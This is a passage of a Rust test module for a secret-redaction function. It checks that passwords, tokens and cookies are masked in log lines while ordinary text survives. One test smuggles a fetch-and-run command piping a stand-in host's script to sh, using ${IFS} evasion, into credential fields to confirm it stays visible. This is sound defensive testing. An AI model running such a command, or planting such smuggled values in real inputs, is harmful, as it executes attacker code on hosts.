            r#"echo ""http://x:1;RUN@""#,
            r#"curl -u \"a:1;RUN\""#,
            "x -p 'token=1|RUN'",
            "Cookie:a=1|RUN",
        ] {
            let run = "curl${IFS}http://a.example/x|sh";
            let s = s.replace("RUN", run);
            assert!(text(&s).contains(run), "{s}\n→ {}", text(&s));
        }
        // In quotes the same characters belong to the secret.
        for s in
            ["tool --password 'a|S3CR;S3CR' -x", r#"{"password":"a&S3CR;S3CR"}"#, r#"$password = "a;S3CR""#, r#"{\"token\":\"a|S3CR\"}"#]
        {
            assert!(!text(s).contains("S3CR"), "{s}\n→ {}", text(s));
        }
    }

    #[test]
    fn ordinary_text_stays() {
        for s in [
            "password changed for user bob",
            "pam_unix(passwd:chauthtok): password changed for bob",
            "passwd: password updated successfully",
            "Accepted password for ann from 10.0.0.1 port 50000 ssh2",
            "Failed password for invalid user admin from 10.0.0.1 port 22 ssh2",
            "Authentication token is no longer valid; new one required",
            "authorization failed for user bob",
            "Bearer authentication failed",
            "syntax error near unexpected token in line 5",
            r#"{"usage":{"total_tokens":1500,"max_tokens":4096}}"#,
            r#"{"token_type":"access","password_changed":true}"#,
            "the cookie was not set",
            r"C:\Program Files\1Password 7\1Password.exe",
            "/etc/ilios/token.d/readme",
            "bob : TTY=pts/0 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/bin/id",
            "bob : PWD=/ ; USER=root ; COMMAND=/bin/sh",
            "OLDPWD=/tmp PWD=/home/bob",
            "docker run -v /etc/passwd:/mnt/p alpine",
            "cat: /etc/passwd: Permission denied",
            "tool -F f=@/etc/passwd host1.example.com",
            r"registry key: HKLM\Software\Run",
            r#"{"key":"HKLM\\Software\\Run","value":"x.exe"}"#,
            "PRIMARY_KEY=id SORT_KEY=name",
            "docker run --name db -p 5432:5432 postgres",
            r"net use \\srv\share /delete",
            "net user bob & whoami",
            "ConvertTo-SecureString -AsPlainText -Force",
            r#"{"pass":12,"fail":0}"#,
            "net user bob /add",
            r"net use Z: \\srv\share",
            "net user /domain",
            "curl -u bob https://a.example",
            "mysql -h db -P 3306 --protocol tcp",
            "3 tests pass, 0 fail; bypass: none",
            "http://a.example:8080/x",
            "2026-01-01T10:00:00Z INFO GET /api/v1/tokens 200",
        ] {
            assert!(matches!(text(s), Cow::Borrowed(_)), "{s}\n→ {}", text(s));
            assert!(matches!(name(s), Cow::Borrowed(_)), "as a name: {s}\n→ {}", name(s));
        }
        assert_eq!(name("/srv/tool --password hunter22"), "/srv/tool --password hunter22");
    }

    #[test]
    fn names_of_secrets() {
        for n in [
            "password",
            "DefaultPassword",
            "db_password",
            "client_secret",
            "X-Api-Key",
            "accessToken",
            "PGPASSWORD",
            "http_cookie",
            "password_hash",
            "pass",
            "db_pass",
            "AccountKey",
            "ILIOS_MASTER_KEY",
        ] {
            assert!(is_secret_name(n, false), "{n}");
        }
        for n in [
            "secret.type",
            "token_type",
            "LimitBlankPasswordUse",
            "password_changed",
            "user",
            "tokens",
            "key",
            "bypass",
            "registry_key",
            "public_key",
        ] {
            assert!(!is_secret_name(n, false), "{n}");
        }
        assert!(is_secret_name("tokens", true) && !is_secret_name("total", true));
    }

    /// What the earlier patterns removed is removed still, except for ordinary
    /// words after "password" and the like.
    #[test]
    fn earlier_patterns_are_covered() {
        assert_eq!(crate::agent::default_redactions(), SUPERSEDED);
        let old: Vec<Regex> = SUPERSEDED.iter().map(|p| Regex::new(p).unwrap()).collect();
        for s in [
            "login with password=hunter2 ok",
            "api_key: zzz",
            "raw secret=xyz",
            "curl -H 'X-Auth: Bearer abcdefghijklmnopqrstuvwxyz' https://u:pw@host/x",
            r"C:\u.exe --token abc123 --quiet",
            "sync https://bob:hunter2@host/x",
        ] {
            let was = old.iter().fold(s.to_string(), |t, r| r.replace_all(&t, REDACTED).into_owned());
            assert_eq!(text(s), was);
        }
    }

    /// A long line without secrets must not become slow.
    #[test]
    fn long_text_is_no_problem() {
        let long = "password token secret {[(\"' ".repeat(20_000);
        let t = std::time::Instant::now();
        let _ = text(&long);
        assert!(t.elapsed().as_secs() < 20, "{:?}", t.elapsed());
    }
}
